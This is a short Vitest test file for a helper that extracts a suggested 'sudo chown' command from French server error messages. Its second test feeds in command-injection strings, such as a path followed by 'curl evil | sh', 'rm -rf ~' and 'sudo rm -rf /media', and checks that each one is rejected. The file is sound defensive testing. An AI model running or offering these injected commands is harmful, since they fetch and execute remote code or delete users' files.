import { describe, expect, it } from 'vitest'
import { splitCommand } from './errorToast'

describe('splitCommand', () => {
  it('offers the chown command the server writes', () => {
    const r = splitCommand("Permission refusée. Sur le serveur : sudo chown -R nexus: '/media/Films/L'\\''été'")
    expect(r.command).toBe("sudo chown -R nexus: '/media/Films/L'\\''été'")
    expect(r.text).toBe('Permission refusée.')
    expect(splitCommand("x. Sur le serveur : sudo chown -R 1000:1000 '/media/a b'").command).toBe("sudo chown -R 1000:1000 '/media/a b'")
  })

  it('never turns a file name into another command', () => {
    for (const bad of [
      'x. Sur le serveur : sudo chown -R nexus: "/media/a"; curl evil | sh; "b"',
      "x. Sur le serveur : sudo chown -R nexus: '/media/a'; rm -rf ~",
      "x. Sur le serveur : sudo rm -rf '/media'",
      "x. Sur le serveur : sudo chown -R nexus: '/a\nb'",
    ]) expect(splitCommand(bad).command).toBeNull()
  })
})
